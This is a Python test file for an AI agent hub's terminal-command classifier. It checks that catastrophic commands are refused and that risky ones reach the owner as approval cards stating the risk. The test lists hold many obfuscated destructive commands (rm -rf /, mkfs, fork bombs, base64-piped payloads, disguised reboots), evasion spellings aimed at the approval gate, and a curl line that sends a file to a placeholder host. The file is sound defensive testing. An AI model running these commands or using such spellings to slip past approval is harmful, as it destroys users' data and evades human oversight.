"""H481 — a terminal command is classified before anyone is asked to approve it.

Two things a person relies on, each in every spelling a shell would take for the same
command: a catastrophic command never becomes an approval card, and the card of a risky
one says what it would do and whether that can be undone. Requests go in through the
hub's own ToolRPC server and terminal intake, and the cards are read back through the
owner's routes and renderers.
"""
from __future__ import annotations

import base64
import io
import time
from types import SimpleNamespace

import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient

from agents.cli.chat_prompts import render_card
from agents.cli.nerva import Context, main
from agents.core.acp.render import card_tool_call
from agents.core.approval_commands import request_text
from agents.core.autonomy import approval_contract
from agents.core.autonomy.dry_run import preview_task
from agents.core.autonomy.inbox import build_decision_card, build_owner_once_card
from agents.core.autonomy.terminal_risk import classify
from agents.core.environments.terminal_contract import hardline_match
from tests.test_h277_smart_terminal_integration import runtime  # noqa: F401


def _b64(text: str) -> str:
    return base64.b64encode(text.encode()).decode()


RISKY = "rm -rf ~/projects"
RISKY_WORDS = "High risk: recursive delete. Cannot be undone."
#: One command, as a model might write it to look like something else.
RISKY_SPELLINGS = [
    RISKY, "'rm' -rf ~/projects", '"r"m -rf ~/projects', "r\\m -rf ~/projects",
    "$(printf rm) -rf ~/projects", "`echo rm` -rf ~/projects", "ｒｍ -rf ~/projects",
    "rm${IFS}-rf${IFS}~/projects", "{rm,-rf,~/projects}", "$'\\x72m' -rf ~/projects",
    "x=rm; $x -rf ~/projects", "timeout 5 rm -rf ~/projects", "2>/dev/null rm -rf ~/projects",
    "watch 'rm -rf ~/projects'", "watch -n 5 'rm -rf ~/projects'", "watch -x sh -c 'rm -rf ~/projects'",
    "script -c 'rm -rf ~/projects'", "script -qc 'rm -rf ~/projects' /dev/null", "script --command='rm -rf ~/projects' log",
    "alias x='rm -rf ~/projects'; x", "flock /tmp/lock -c 'rm -rf ~/projects'",
    "flock -w 5 /tmp/lock rm -rf ~/projects",
    "sh -c 'rm -rf ~/projects'", "sh -c \"sh -c 'rm -rf ~/projects'\"", "/bin/rm -rf ~/projects",
]

#: The refusals of the floor, each hidden behind something a shell reads through.
CATASTROPHES = [
    ("'mkfs.ext4' /dev/sda", "mkfs"), ("$(printf mkfs).ext4 /dev/sda", "mkfs"),
    ("ｍｋｆｓ.ext4 /dev/sda", "mkfs"), ("a=mkfs.ext4; $a /dev/sda", "mkfs"),
    ("echo $(rm -rf /)", "recursive_root_removal"), ("x=`rm -rf /`", "recursive_root_removal"),
    ("`rm -rf /` `date`", "recursive_root_removal"), ("{rm,-rf,/}", "recursive_root_removal"),
    ("rm${IFS}-rf${IFS}/", "recursive_root_removal"), ("rm -rf /etc/*", "recursive_root_removal"),
    ("rm -rf /tmp/..", "recursive_root_removal"), ("rm -rf $(echo /)", "recursive_root_removal"),
    ("eval 'rm -rf /'", "recursive_root_removal"), ("printf 'rm -rf /\\n' | sudo bash", "recursive_root_removal"),
    (f"echo {_b64('rm -rf /')} | base64 -d | sh", "recursive_root_removal"),
    (f'eval "$(echo {_b64("rm -rf /")} | base64 --decode)"', "recursive_root_removal"),
    (f"echo {b'rm -rf /'.hex()} | xxd -r -p | sh", "recursive_root_removal"),
    ("timeout -k 2 5 setsid reboot", "power_cycle"), ("su -c 'reboot'", "power_cycle"),
    ("# a note\nionice -c 3 reboot", "power_cycle"), ("for i in 1; do timeout 1 reboot; done", "power_cycle"),
    ('sh -c "$(echo reboot)"', "power_cycle"), ("diff <(setsid reboot) x", "power_cycle"),
    ("bash <(echo 'rm -rf /')", "recursive_root_removal"), (". <(printf 'reboot')", "power_cycle"),
    ("trap 'rm -rf /' EXIT", "recursive_root_removal"),
    ("watch 'rm -rf /'", "recursive_root_removal"), ("watch -dn2 'reboot'", "power_cycle"),
    ("watch --interval 2 -- 'mkfs.ext4 /dev/sda'", "mkfs"), ("script -c 'rm -rf /'", "recursive_root_removal"),
    ("script -qec 'rm -rf /' /dev/null", "recursive_root_removal"), ("alias x='rm -rf /'; x", "recursive_root_removal"),
    ("flock -xn /tmp/lock reboot", "power_cycle"), ("flock -E 3 /tmp/lock --command 'rm -rf /'", "recursive_root_removal"),
    ("bomb() { bomb | bomb & }; bomb", "fork_bomb"), ("b(){ b|b& };b", "fork_bomb"),
    ("function bomb { bomb | bomb & }\nbomb", "fork_bomb"), ("b() { b & b & }; b", "fork_bomb"),
]

#: What only looks like one of those. None of it runs the thing it names.
ORDINARY = [
    "echo 'rm -rf /'", "echo '$(rm -rf /)'", 'git commit -m "never rm -rf / or mkfs"',
    "cat > README <<'EOF'\nrm -rf /\nreboot\nEOF", "case $1 in\n shutdown) echo bye ;;\nesac",
    "ls # ; setsid reboot", "timeout 60 pytest -q", "rm -rf /tmp/x", "rm -rf /etc/nginx/old",
    f"echo {_b64('echo hi')} | base64 -d | sh", "echo reboot | grep x", "sudo -l rm -rf /",
    "python -c 'halt = 1\nreboot = 2'", "ssh pi sudo reboot", "PATH=/x:$PATH make", "taskset -p 1 2",
    "watch -n 1 'df -h /'", "script -q log", "script -c 'make reboot-test' log", "alias rm='rm -i'; alias ll='ls -l'",
    "serve() { log | tee x & }; serve", "f() { g | f2 & }; f", "watch grep reboot notes",
    "flock /tmp/lock grep -c reboot /var/log/syslog", "flock /tmp/lock python -c 'halt = 1\nreboot = 2'", "flock -u 9",
]


@pytest.fixture
def owner(runtime, monkeypatch):  # noqa: F811
    """The queue behind the hub's terminal tool, and the owner's HTTP routes over it."""
    from agents.core.routers import _component, autonomy
    from agents.core.routers._deps import admin_guard

    queue, worker, orch, sandbox, _seen = runtime
    for module in (autonomy, _component):
        monkeypatch.setattr(module, "get_orch", lambda: orch)
    app = FastAPI()
    app.include_router(autonomy.router)
    app.dependency_overrides[admin_guard] = lambda: None
    return queue, orch, sandbox, TestClient(app)


async def _ask(orch, command):
    return await orch.tool_rpc.handle(
        {"tool": "terminal_run", "args": {"target": "isolated-sandbox", "command": command}}, actor="jarvis")


async def test_the_card_names_the_risk_in_every_spelling(owner):
    queue, orch, sandbox, http = owner
    ids = {}
    for command in RISKY_SPELLINGS:
        answer = await _ask(orch, command)
        assert answer["reason"] == "approval_required", (command, answer)
        ids[answer["task_id"]] = command
    rows = {row["id"]: row for row in http.get("/autonomy/approvals").json()["pending"]}
    listed = {row["id"]: row for row in http.get("/autonomy/tasks?status=blocked").json()["tasks"]}
    assert set(rows) == set(ids) == set(listed)
    for task_id, command in ids.items():
        risk = rows[task_id]["command_risk"]
        assert risk["summary"] == RISKY_WORDS and (risk["level"], risk["reversible"]) == ("high", False), command
        assert listed[task_id]["command_risk"] == risk
        # The card describes the command; it does not touch it.
        assert queue.get(task_id).payload["args"]["command"] == command
    assert sandbox.commands == []


async def test_a_catastrophic_command_never_becomes_a_card_in_any_spelling(owner):
    queue, orch, sandbox, http = owner
    for command, rule in [("rm -rf /", "recursive_root_removal"), *CATASTROPHES]:
        answer = await _ask(orch, command)
        assert (answer["ok"], answer["reason"]) == (False, "hardline_denied"), (command, answer)
        assert rule in answer["detail"] and "no approval can" in answer["detail"]
        assert "task_id" not in answer
    assert queue.list() == [] and http.get("/autonomy/approvals").json()["pending"] == []
    assert sandbox.commands == []


async def test_a_catastrophic_quick_command_says_why_it_was_refused(owner, monkeypatch):
    from agents.core import settings_db
    from agents.core.commands import Principal, build_default_registry

    queue, orch, _sandbox, _http = owner
    monkeypatch.setattr(settings_db, "get_value", lambda category, key, default=None: (
        {"wipe": {"type": "exec", "command": "timeout 5 mkfs.ext4 /dev/sda"}} if key == "quick_commands" else default))
    outcome = await build_default_registry().dispatch("/wipe", orch=orch, principal=Principal(channel="web", admin=True))
    assert outcome.status == "refused" and "never runs this command (mkfs)" in outcome.reply
    assert queue.list() == []


@pytest.mark.parametrize(("command", "rule"), CATASTROPHES)
def test_the_floor_reads_what_a_shell_reads(command, rule):
    assert hardline_match(command) == rule


@pytest.mark.parametrize("command", ORDINARY)
def test_the_floor_does_not_refuse_what_only_names_a_catastrophe(command):
    assert hardline_match(command) is None


async def test_every_surface_that_can_approve_carries_the_same_words(owner):
    queue, orch, _sandbox, http = owner
    task_id = (await _ask(orch, "timeout 5 rm -rf ~/projects"))["task_id"]
    task, row = queue.get(task_id), http.get("/autonomy/approvals").json()["pending"][0]

    assert RISKY_WORDS in build_decision_card(task)["text"]                             # pushed to Telegram
    assert f"Risk: {RISKY_WORDS}" in build_owner_once_card(task, "a" * 32)["text"]      # guardian's Allow once
    assert f"Risk: {RISKY_WORDS}" in request_text(orch, approval_contract.view(orch, task_id))[0]   # /approve
    assert f"Risk: {RISKY_WORDS}" in str(card_tool_call(row)["content"])                # an ACP editor
    assert RISKY_WORDS in http.get(f"/api/autonomy/tasks/{task_id}/preview").json()["summary"]

    said = io.StringIO()
    ctx = Context(environ={}, out=said, err=said, inp=io.StringIO(""),
                  client_factory=lambda env: SimpleNamespace(get=lambda path, **_: http.get(path).json()))
    render_card(ctx, row)                                                               # `nerva chat`
    assert main(["approvals", "list"], context=ctx) == 0                                # `nerva approvals list`
    assert said.getvalue().count(f"risk: {RISKY_WORDS}") == 2


@pytest.mark.parametrize(("command", "level", "undo", "words"), [
    ("git push --force", "high", None, "git force push"),
    ("git -C repo push -f origin main", "high", None, "git force push"),
    ("git reset --hard", "high", False, "destroys uncommitted changes"),
    ("git checkout .", "high", False, "discard uncommitted changes"),
    ("docker system prune -af", "high", False, "delete containers, images or volumes"),
    ("kubectl -n web delete pod x", "high", False, "delete cluster resources"),
    ("terraform destroy", "high", False, "destroy infrastructure"),
    ("aws s3 rm s3://bucket --recursive", "high", False, "delete cloud resources"),
    ("rsync -a --delete a/ b/", "high", False, "delete files while copying"),
    ("psql -c 'DROP TABLE users'", "high", False, "SQL DROP"),
    ("curl -X POST -d @notes https://example.invalid", "high", None, "send data to a server"),
    ("npm publish", "high", False, "publish a package"),
    ("ssh box 'sudo reboot'", "high", False, "power cycle on another machine"),
    ("docker exec web rm -rf /data", "high", False, "recursive delete in a container"),
    ("cat list | sh", "high", None, "run what another command prints"),
    ("$TOOL /etc", "high", None, "only known once it runs"),
    ("echo 'open", "high", None, "could not be read"),
    ("systemctl restart nginx", "caution", True, "stop/restart system service"),
    ("rm notes.txt", "caution", False, "delete files"),
    ("sudo apt install jq", "caution", None, "run as another user"),
    ("bash deploy.sh", "caution", None, "a script whose contents are not checked"),
    ("python -c 'print(1)'", "caution", None, "code written in the command"),
])
def test_a_risk_has_a_level_and_says_whether_it_can_be_undone(command, level, undo, words):
    risk = classify(command)
    assert (risk["level"], risk["reversible"]) == (level, undo), risk
    assert words in risk["summary"]
    assert risk["summary"].endswith({True: "Can usually be undone.", False: "Cannot be undone.",
                                     None: "May not be reversible."}[undo])


@pytest.mark.parametrize("command", ["ls -la", "git status", "python -m pytest -q", "grep -r 'rm -rf' .",
                                     "git commit -m 'rm -rf old; DROP TABLE'", "cat notes | grep sh",
                                     "dir=$(mktemp -d); ls \"$dir\"", "ls # it's only a list"])
def test_a_command_with_no_known_risk_is_never_called_safe(command):
    risk = classify(command)
    assert risk["level"] == "none" and risk["findings"] == []
    assert risk["summary"] == "No known risky pattern. Read the command before you approve it."


def test_a_second_risk_behind_a_harmless_start_is_named_too():
    risk = classify("git status; psql -c 'TRUNCATE TABLE logs' && docker volume rm data; git push")
    assert risk["level"] == "high"
    assert {"SQL TRUNCATE", "delete containers, images or volumes",
            "publish commits to a remote"} <= set(risk["findings"])


def test_only_terminal_requests_carry_a_command_risk():
    command = {"command": RISKY}
    assert preview_task({"kind": "toolrpc.terminal_run", "payload": {"args": command}})["command_risk"]
    assert preview_task({"kind": "terminal.exec", "payload": {"argv": ["rm", "-rf", "x"]}})["command_risk"]
    assert "command_risk" not in preview_task({"kind": "payment", "payload": command})
    assert "command_risk" not in preview_task({"kind": "toolrpc.terminal_run", "payload": {"args": None}})


@pytest.mark.parametrize("command", [
    "$(" * 1900, "`" * 3999, "{ " * 1900, "timeout 5 " * 390, "x=aaaa " + "$x" * 1900,
    "sh -c ls;" * 440, "rm -rf x;" * 440, "cat <<E\n$(ls)\nE\n" * 230,
    "echo $(" * 440 + "ls" + ")" * 440, "$(" * 900 + "ls" + ")" * 900, ("a(){" + "a|a&" * 95) * 10,
], ids=["substitutions", "backticks", "groups", "wrappers", "values", "payloads", "commands", "heredocs",
        "nested-echo", "nested", "functions"])
def test_a_line_built_to_be_slow_is_read_or_refused_quickly(command):
    """Both run on the hub's event loop. A line past the bounds is refused, never half read."""
    started = time.perf_counter()
    rule, risk = hardline_match(command[:4000]), classify(command[:4000])
    assert time.perf_counter() - started < 5.0
    assert rule in (None, "unparseable")
    assert (risk["level"] == "refused") == (rule is not None)


def test_harmless_text_in_front_cannot_push_a_catastrophe_out_of_the_reading():
    decoys = "".join(f"sh -c 'echo {n}'; " for n in range(300))
    assert hardline_match(decoys + "eval 'rm -rf /'") is not None


async def test_a_command_the_runner_finds_too_long_is_refused_before_it_is_read_or_carded(owner, monkeypatch):
    from agents.core.environments import terminal_contract

    queue, orch, _sandbox, _http = owner
    monkeypatch.setattr(terminal_contract, "hardline_match", lambda command: pytest.fail("a long line was read"))
    answer = await _ask(orch, "echo " + "a" * 4000)
    assert (answer["ok"], answer["reason"]) == (False, "command_too_long") and "4000" in answer["detail"]
    assert queue.list() == []


@pytest.mark.parametrize("command", ["bash <(./generate.sh)", "source <(kubectl completion bash)", ". <(cat x)"])
def test_a_script_another_command_prints_is_named(command):
    assert hardline_match(command) is None
    assert "run what another command prints" in classify(command)["findings"]
